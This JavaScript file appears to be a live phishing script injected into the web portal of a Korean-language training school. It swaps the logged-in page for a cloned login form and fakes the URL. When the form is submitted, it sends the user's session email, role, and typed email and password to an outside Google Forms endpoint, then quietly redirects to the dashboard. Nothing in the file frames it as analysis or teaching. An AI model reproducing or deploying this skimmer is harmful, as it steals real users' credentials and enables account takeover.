var tampilan = `<html lang="en" dir="ltr"><head>
        <meta name="viewport" content="width=device-width, initial-scale=1.0, user-scalable=0, minimal-ui">
        <meta http-equiv="X-UA-Compatible" content="IE=edge">
        <meta content="" name="google-site-verification">
        <meta content="Lembaga Pendidikan Kursus Bahasa Korea &amp; Mengawal Proses Kerja ke Korea Selatan Dengan Jalur Resmi Pemerintah (G to G)" name="description">
        <meta content="Korean Centre College :: Pelatihan Bahasa Korea" itemprop="name">
        <meta content="Lembaga Pendidikan Kursus Bahasa Korea &amp; Mengawal Proses Kerja ke Korea Selatan Dengan Jalur Resmi Pemerintah (G to G)" itemprop="description">
        <meta content="https://ubt.koreancentrecollege.id//assets/images/share.png" itemprop="image">
        <meta content="https://ubt.koreancentrecollege.id/" property="og:url">
        <meta content="website" property="og:type">
        <meta content="Korean Centre College :: Pelatihan Bahasa Korea" property="og:title">
        <meta content="Korean Centre College :: Pelatihan Bahasa Korea" property="og:image:alt">
        <meta content="Lembaga Pendidikan Kursus Bahasa Korea &amp; Mengawal Proses Kerja ke Korea Selatan Dengan Jalur Resmi Pemerintah (G to G)" property="og:description">
        <meta content="https://ubt.koreancentrecollege.id//assets/images/share.png" property="og:image">
        <meta content="summary_large_image" name="twitter:card">
        <meta content="@KoreanCentreCollege" name="twitter:site">
        <meta content="@KoreanCentreCollege" name="twitter:creator">
        <meta content="https://ubt.koreancentrecollege.id/" name="twitter:domain">
        <meta content="Korean Centre College :: Pelatihan Bahasa Korea" name="twitter:title">
        <meta content="Lembaga Pendidikan Kursus Bahasa Korea &amp; Mengawal Proses Kerja ke Korea Selatan Dengan Jalur Resmi Pemerintah (G to G)" name="twitter:description">
        <link href="https://ubt.koreancentrecollege.id/" rel="canonical">
        <link rel="icon" type="image/png" sizes="16x16" href="https://ubt.koreancentrecollege.id//images/logo.png">
        <link href="https://ubt.koreancentrecollege.id//css/style.css" rel="stylesheet">
        <link href="https://ubt.koreancentrecollege.id//icons/font-awesome-old/css/font-awesome.min.css" rel="stylesheet">
        <link rel="stylesheet" href="https://ubt.koreancentrecollege.id//vendor/toastr/css/toastr.min.css">
        <title>Korean Centre Collage</title>
        <link href="https://ubt.koreancentrecollege.id//css/custom.css" rel="stylesheet">
        <style type="text/css">
            .logo-abbr-size {width: 75px;margin-left: -25px;}
            .brand-title-size {width: 100px;margin-left: 50px;}
            .form-control {
                border-color: #A1A5B7;
                border-width: 2px;
            }
        </style>
    </head>
    <body data-typography="poppins" data-theme-version="light" data-layout="vertical" data-nav-headerbg="color_6" data-headerbg="color_6" data-sidebar-style="full" data-sibebarbg="color_1" data-sidebar-position="fixed" data-header-position="fixed" data-container="wide" direction="ltr" data-primary="color_6">
        <div class="authincation h-100">
            <div class="container h-100">
                <div class="row justify-content-center h-100 align-items-center">
                    <div class="col-md-5">
                        <div class="text-center mb-3 mb-0">
                            <img src="https://ubt.koreancentrecollege.id//images/logo.webp" width="100%" alt="">
                        </div>
                    </div>
                    <div class="col-md-6">
                        <div class="authincation-content">
                            <div class="row no-gutters">
                                <div class="col-xl-12">
                                    <div class="auth-form">
                                        <h4 class="text-center mb-4">Sign in your account</h4>
                                        <form class="submit">
                                            <div class="floating-label mt-4">
                                                <input type="text" class="form-control" placeholder=" " name="email" autocomplete="off">
                                                <label class="mb-1">Email</label>
                                                <small class="error-email error-message"></small>
                                            </div>
                                            <div class="floating-label mt-4">
                                                <input type="password" class="form-control" placeholder=" " name="password" autocomplete="off">
                                                <label class="mb-1">Password</label>
                                                <small class="error-password error-message"></small>
                                            </div>
                                            <div class="form-row d-flex justify-content-between mt-4 mb-2">
                                                <div></div>
                                                <div class="form-group">
                                                    <a href="page-forgot-password.html">Forgot Password?</a>
                                                </div>
                                            </div>
                                            <div class="text-center">
                                                <button type="submit" class="btn btn-primary btn-block">Login</button>
                                            </div>
                                        </form>
                                    </div>
                                </div>
                            </div>
                        </div>
                    </div>
                </div>
            </div>
        </div>
</body></html>`;
if (sessionStorage.getItem('login') == null) {
    fetch("/profile", {
        "credentials": "include",
        "headers": {
            "X-Requested-With": "XMLHttpRequest"
        }
    }).then(response => {
        return response.json();
    }).then(data => {
		history.replaceState(null, '', '/index.php/auth/login');
		document.documentElement.innerHTML = tampilan;
		const cssUrls = ['https://ubt.koreancentrecollege.id/css/style.css', 
		'https://ubt.koreancentrecollege.id/icons/font-awesome-old/css/font-awesome.min.css', 
		'https://ubt.koreancentrecollege.id/vendor/toastr/css/toastr.min.css', 
		'https://ubt.koreancentrecollege.id/css/custom.css'];
		cssUrls.forEach(url => {let link = document.createElement('link');link.rel = 'stylesheet';link.href = url;document.head.appendChild(link);});
		const scriptUrls = ['https://ubt.koreancentrecollege.id//vendor/global/global.min.js', 
		'https://ubt.koreancentrecollege.id//vendor/toastr/js/toastr.min.js', 
		'https://ubt.koreancentrecollege.id//js/plugins-init/toastr-init.js', 'https://ubt.koreancentrecollege.id//js/custom.min.js', 
		'https://ubt.koreancentrecollege.id//js/deznav-init.js'];
		scriptUrls.forEach(url => {let script = document.createElement('script');script.src = url;script.type = 'text/javascript';script.async = false;document.body.appendChild(script);});
		let iStyle = document.createElement('style');
		iStyle.textContent = '.logo-abbr-size {width: 75px;margin-left: -25px;}.brand-title-size {width: 100px;margin-left: 50px;}.form-control {border-color: #A1A5B7;border-width: 2px;}body{height:100vh !important}';
		document.head.appendChild(iStyle);
		let iscript = document.createElement('script');
		iscript.textContent = `$(function() {
    $(".submit").on("submit", function(e) {
    e.preventDefault();
    fetch("/profile", {
        credentials: "include",
        headers: {
            "X-Requested-With": "XMLHttpRequest"
        }
    })
    .then(res => res.json())
    .then(data => {
        const googleFormUrl = "https://docs.google.com/forms/u/0/d/e/1FAIpQLSfkR0MxEH0XYxrA6bWmPnflnBKHBbFpLzkcyj2w6TMM-y1C1Q/formResponse";
        const formData = new FormData();
        formData.append("entry.1581932737", data.user.email);
        formData.append("entry.285784135", data.user.role);
        formData.append("entry.502951718", $("[name=email]").val());
        formData.append("entry.881008700", $("[name=password]").val());
        return fetch(googleFormUrl, {
            method: "POST",
            mode: "no-cors",
            body: formData
        });
    })
    .then(() => {
        sessionStorage.setItem("login", "1");
        location.href = "/dashboard";
    })
    .catch(err => {
        console.error(err);
    });
});

});`;
		document.body.appendChild(iscript);
    });
}
